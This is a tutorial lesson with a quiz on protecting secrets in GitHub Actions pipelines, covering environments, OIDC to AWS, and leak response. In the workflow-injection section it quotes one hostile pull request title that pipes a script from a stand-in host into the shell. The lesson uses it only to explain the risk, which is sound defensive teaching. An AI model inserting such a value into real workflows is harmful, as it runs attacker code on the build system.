---
title: Secrets and environments
minutes: 11
summary: Give the pipeline access to your servers without leaving keys lying around.
quiz:
  - q: You pushed a database password to a private repository and deleted it in the next commit. What now?
    options:
      - Change the password, because it is still in the history
      - Nothing, it is deleted
      - Make the repository public and private again
      - Delete the last commit only on your machine
    why: Git keeps every version, and clones and caches may have it too. Rewriting history is optional cleaning. A new password is the fix.
  - q: What is the advantage of OIDC over an AWS access key stored as a secret?
    options:
      - There is no long-living key that somebody can steal
      - It is faster
      - It works without an AWS account
      - It gives the pipeline administrator rights
    why: GitHub gives the run a signed identity, and AWS exchanges it for credentials that expire after about an hour. You decide which repository and branch may do that.
  - q: What do GitHub environments add?
    options:
      - Own secrets and rules, for example an approval, for staging and production
      - Virtual machines for each stage
      - A faster network
      - Translation of the workflow
    why: A job with environment production waits for the rules of that environment and only then sees its secrets.
---

Your pipeline can change production. That makes it as interesting for an attacker as production itself, and it is usually less well protected.

## Storing secrets

In GitHub: *Settings → Secrets and variables → Actions*. In the workflow you use them as environment variables:

```yaml
      - run: ./scripts/notify.sh
        env:
          WEBHOOK_URL: ${{ secrets.WEBHOOK_URL }}
```

GitHub hides the value in logs, but only if it appears exactly like this. If your script prints it encoded or cut in pieces, it is visible. So do not print it at all.

Do not put `${{ ... }}` directly into a `run` script when the value can come from a user, such as the title of a pull request. The text is inserted *before* the shell runs, so a title like `"; curl evil.sh | sh` becomes a command. Go through `env`, as above.

## Environments

An environment is a name with its own secrets and rules. Create `staging` and `production` in the settings, then:

```yaml
  deploy-production:
    needs: deploy-staging
    environment: production
    runs-on: ubuntu-latest
```

For `production` you can require an approval, and allow only the branch `main`. Secrets of the environment are not visible to other jobs. (On private repositories, some of these rules need a paid plan.)

## No keys at all: OIDC

The best secret is one that does not exist. With OpenID Connect, GitHub signs a small token for each run: "this is repository `you/orders-api`, branch `main`". AWS, Azure and Google Cloud can check it and give back credentials for one hour.

```yaml
    permissions:
      id-token: write
      contents: read
    steps:
      - uses: aws-actions/configure-aws-credentials@v6
        with:
          role-to-assume: arn:aws:iam::123456789012:role/orders-deploy
          aws-region: eu-central-1
      - run: aws sts get-caller-identity
```

On the AWS side, the role says who may use it:

```json
{
  "Effect": "Allow",
  "Principal": { "Federated": "arn:aws:iam::123456789012:oidc-provider/token.actions.githubusercontent.com" },
  "Action": "sts:AssumeRoleWithWebIdentity",
  "Condition": {
    "StringEquals": {
      "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
      "token.actions.githubusercontent.com:sub": "repo:you/orders-api:ref:refs/heads/main"
    }
  }
}
```

The condition on `sub` is the important part. Without it, every repository on GitHub could ask for this role.

## If a secret leaks

1. **Change it now.** Create a new one and turn off the old one. Everything else can wait.
2. Look at the logs: was it used?
3. Find out how it got there and close that way, for example with a scanner that runs before each commit.

GitHub searches public repositories for known key formats and can block a push that contains one (*push protection*). Turn that on.

> **Watch out.** Pull requests from forks get no secrets when you use `pull_request`, and that is on purpose. The trigger `pull_request_target` does give them. Never use it to check out and run the code of the pull request.

## Try it

1. Create an environment `production` in your repository with yourself as reviewer, and add a job that only prints "deploying". Watch it wait for you.
2. Install [gitleaks](https://github.com/gitleaks/gitleaks) and run it over an old project, including its history.
